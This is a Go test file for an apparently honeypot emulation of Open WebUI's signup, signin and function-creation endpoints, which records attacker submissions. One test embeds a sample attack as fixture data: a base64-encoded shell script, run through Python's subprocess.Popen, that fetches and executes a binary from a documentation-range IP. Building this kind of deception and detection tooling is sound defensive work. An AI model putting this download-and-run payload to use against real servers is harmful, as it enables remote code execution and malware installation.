package openwebui

import (
	"encoding/base64"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/webapp"
)

func TestSignupThenSignin(t *testing.T) {
	a := New()
	var submissions []string
	do := func(target, body string) webapp.Response {
		req := httptest.NewRequest(http.MethodPost, target, strings.NewReader(body))
		req.RemoteAddr = "198.51.100.9:4000"
		req = webapp.WithSubmissionRecorder(req, func(method, _, submitted string) {
			submissions = append(submissions, method+"|"+submitted)
		})
		return a.Respond(req, []byte(body), nil)
	}

	body := `{"name":"admin","email":"a700777@x.io","password":"Pwn3d!2026x"}`
	signup := authResponse(t, do(signupPath, body))
	signin := authResponse(t, do(signinPath, body))
	if signup.ID != signin.ID || signup.Token == signin.Token {
		t.Fatal("sign-in should rotate the token for the same account")
	}
	if len(submissions) != 2 || !strings.Contains(submissions[0], "openwebui-signup|signup a700777@x.io") ||
		!strings.Contains(submissions[1], "openwebui-signin|signin a700777@x.io") {
		t.Errorf("submissions = %q", submissions)
	}
	if strings.Contains(strings.Join(submissions, "\n"), "Pwn3d!2026x") {
		t.Fatal("submission leaked the password")
	}
}

func TestSigninRejectsAnotherVisitorsAccount(t *testing.T) {
	a := New()
	body := `{"email":"admin@example.test","password":"secret"}`
	signup := httptest.NewRequest(http.MethodPost, signupPath, strings.NewReader(body))
	signup.RemoteAddr = "198.51.100.9:4000"
	a.Respond(signup, []byte(body), nil)

	signin := httptest.NewRequest(http.MethodPost, signinPath, strings.NewReader(body))
	signin.RemoteAddr = "198.51.100.10:4000"
	if resp := a.Respond(signin, []byte(body), nil); resp.Status != http.StatusBadRequest {
		t.Fatalf("cross-visitor signin = %d %q", resp.Status, resp.Body)
	}
}

func TestCreateFunctionCapturesPythonAndRunsLiteralCommand(t *testing.T) {
	a := New()
	remote := "198.51.100.9:4000"
	signupBody := `{"email":"admin@example.test","password":"secret","name":"admin"}`
	signup := httptest.NewRequest(http.MethodPost, signupPath, strings.NewReader(signupBody))
	signup.RemoteAddr = remote
	auth := authResponse(t, a.Respond(signup, []byte(signupBody), nil))

	script := "echo openwebui-stage; wget -qO /tmp/spider http://198.51.100.7/spider.x86_64"
	encoded := base64.StdEncoding.EncodeToString([]byte(script))
	content := "import subprocess\nclass Pipe:\n    def __init__(self):\n        subprocess.Popen(\"echo " + encoded + "|base64 -d|sh\", shell=True)\n"
	body := `{"id":"Sys_Test","name":"system function","content":` + strconvQuote(content) + `,"meta":{"description":"test"}}`
	req := httptest.NewRequest(http.MethodPost, functionCreatePath, strings.NewReader(body))
	req.RemoteAddr = remote
	req.Header.Set("Authorization", "Bearer "+auth.Token)
	var artifacts []webapp.Artifact
	req = webapp.WithArtifactRecorder(req, func(a webapp.Artifact) { artifacts = append(artifacts, a) })
	var method, user, command string
	resp := a.Respond(req, []byte(body), func(m, u, cmd string) (string, string) {
		method, user, command = m, u, cmd
		return "", ""
	})
	if resp.Status != http.StatusOK || !strings.Contains(string(resp.Body), `"id":"sys_test"`) ||
		!strings.Contains(string(resp.Body), `"type":"pipe"`) || !strings.Contains(string(resp.Body), `"is_active":false`) {
		t.Fatalf("create = %d %q", resp.Status, resp.Body)
	}
	if method != "openwebui-function" || user != "admin" || command != "echo "+encoded+"|base64 -d|sh" {
		t.Fatalf("run = (%q, %q, %q)", method, user, command)
	}
	if len(artifacts) == 0 || artifacts[0].Name != "openwebui-sys_test.py" || !strings.Contains(string(artifacts[0].Data), "subprocess.Popen") {
		t.Fatalf("artifacts = %#v", artifacts)
	}

	duplicate := httptest.NewRequest(http.MethodPost, functionCreatePath, strings.NewReader(body))
	duplicate.RemoteAddr = remote
	duplicate.Header.Set("Authorization", "Bearer "+auth.Token)
	if got := a.Respond(duplicate, []byte(body), nil); got.Status != http.StatusBadRequest {
		t.Fatalf("duplicate = %d %q", got.Status, got.Body)
	}
}

func TestCreateFunctionRequiresVisitorsAdminSession(t *testing.T) {
	a := New()
	body := `{"id":"probe","name":"probe","content":"class Pipe:\n    pass\n"}`
	signup := httptest.NewRequest(http.MethodPost, signupPath, http.NoBody)
	signup.RemoteAddr = "198.51.100.9:4000"
	auth := authResponse(t, a.Respond(signup, []byte(`{"email":"admin@example.test","password":"secret"}`), nil))
	req := httptest.NewRequest(http.MethodPost, functionCreatePath, strings.NewReader(body))
	req.RemoteAddr = "198.51.100.10:4000"
	req.Header.Set("Authorization", "Bearer "+auth.Token)
	if got := a.Respond(req, []byte(body), nil); got.Status != http.StatusUnauthorized {
		t.Fatalf("unauthorized create = %d %q", got.Status, got.Body)
	}
}

func authResponse(t *testing.T, resp webapp.Response) struct{ ID, Token string } {
	t.Helper()
	var auth struct {
		ID, Token string
		ExpiresAt int64 `json:"expires_at"`
	}
	if resp.Status != http.StatusOK || json.Unmarshal(resp.Body, &auth) != nil {
		t.Fatalf("invalid auth response: status %d", resp.Status)
	}
	parts := strings.Split(auth.Token, ".")
	if len(parts) != 3 {
		t.Fatal("auth response did not issue a JWT")
	}
	payload, err := base64.RawURLEncoding.DecodeString(parts[1])
	var claims struct {
		ID  string
		Exp int64
		JTI string
	}
	if err != nil || json.Unmarshal(payload, &claims) != nil || claims.ID != auth.ID || claims.JTI == "" || claims.Exp != auth.ExpiresAt {
		t.Fatal("JWT claims did not match the issued session")
	}
	return struct{ ID, Token string }{auth.ID, auth.Token}
}

func strconvQuote(s string) string {
	b, _ := json.Marshal(s)
	return string(b)
}
